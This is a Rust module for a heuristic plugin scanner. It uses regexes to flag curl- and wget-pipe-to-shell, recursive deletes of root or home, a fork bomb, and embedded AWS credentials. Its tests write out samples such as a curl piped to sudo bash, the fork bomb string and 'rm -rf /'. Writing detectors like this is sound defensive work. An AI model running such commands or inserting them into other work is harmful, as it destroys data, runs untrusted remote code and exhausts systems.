//! A small built-in heuristic scanner for the `scanned` badge: it flags obviously
//! dangerous patterns in hook and passthrough artifacts. Production would also run
//! dedicated scanners; this is the offline default.

use std::sync::LazyLock;

use regex::Regex;

use crate::core::loader::load_plugin_dir;

#[derive(Debug, Clone, PartialEq)]
pub struct ScanFinding {
    pub file: String,
    pub pattern: &'static str,
    pub line: usize,
}

#[derive(Debug, Clone, PartialEq)]
pub struct ScanResult {
    pub clean: bool,
    pub findings: Vec<ScanFinding>,
}

static DANGEROUS: LazyLock<Vec<(Regex, &'static str)>> = LazyLock::new(|| {
    [
        (r"rm\s+-rf?\s+[/~]", "recursive force delete of root/home"),
        (r"curl\s+[^|]*\|\s*(sudo\s+)?(ba)?sh", "curl-pipe-to-shell"),
        (r"wget\s+[^|]*\|\s*(ba)?sh", "wget-pipe-to-shell"),
        (r":\(\)\s*\{\s*:\s*\|\s*:&\s*\}\s*;\s*:", "fork bomb"),
        (
            r"(?i)(?-u:\b)(AKIA[0-9A-Z]{16}|aws_secret_access_key)",
            "embedded AWS credential",
        ),
    ]
    .into_iter()
    .map(|(re, name)| (Regex::new(re).unwrap(), name))
    .collect()
});

/// Every dangerous pattern in `text`, by line (1-based).
pub fn scan_text(file: &str, text: &str) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    for (i, line) in text.split('\n').enumerate() {
        for (re, name) in DANGEROUS.iter() {
            if re.is_match(line) {
                findings.push(ScanFinding {
                    file: file.to_string(),
                    pattern: name,
                    line: i + 1,
                });
            }
        }
    }
    findings
}

/// Scan a plugin's hook and passthrough artifacts.
pub fn scan_plugin(plugin_dir: &str) -> ScanResult {
    let Ok(fb) = load_plugin_dir(plugin_dir) else {
        return ScanResult {
            clean: false,
            findings: vec![ScanFinding {
                file: plugin_dir.to_string(),
                pattern: "could not load plugin",
                line: 0,
            }],
        };
    };
    let mut findings = Vec::new();
    for c in &fb.plugin.components {
        if !matches!(c.kind(), "hook" | "passthrough" | "file") {
            continue;
        }
        let reference = c.reference();
        let mut files = fb.list(reference);
        if files.is_empty() {
            files.push(reference.to_string());
        }
        for f in files {
            // An unreadable artifact is skipped.
            if let Ok(text) = fb.read_string(&f) {
                findings.extend(scan_text(&f, &text));
            }
        }
    }
    ScanResult {
        clean: findings.is_empty(),
        findings,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn patterns(text: &str) -> Vec<&'static str> {
        scan_text("f", text)
            .into_iter()
            .map(|f| f.pattern)
            .collect()
    }

    #[test]
    fn flags_curl_piped_to_sudo_bash() {
        assert_eq!(
            patterns("curl -fsSL https://x | sudo bash"),
            ["curl-pipe-to-shell"]
        );
    }

    #[test]
    fn flags_a_fork_bomb() {
        assert_eq!(patterns(":(){ :|:& };:"), ["fork bomb"]);
    }

    #[test]
    fn flags_an_aws_key_in_any_case() {
        assert_eq!(
            patterns("export AWS_SECRET_ACCESS_KEY=x"),
            ["embedded AWS credential"]
        );
    }

    #[test]
    fn reports_the_line_number() {
        assert_eq!(scan_text("f", "ok\nrm -rf /")[0].line, 2);
    }

    #[test]
    fn a_relative_delete_is_fine() {
        assert_eq!(patterns("rm -rf build"), Vec::<&str>::new());
    }
}
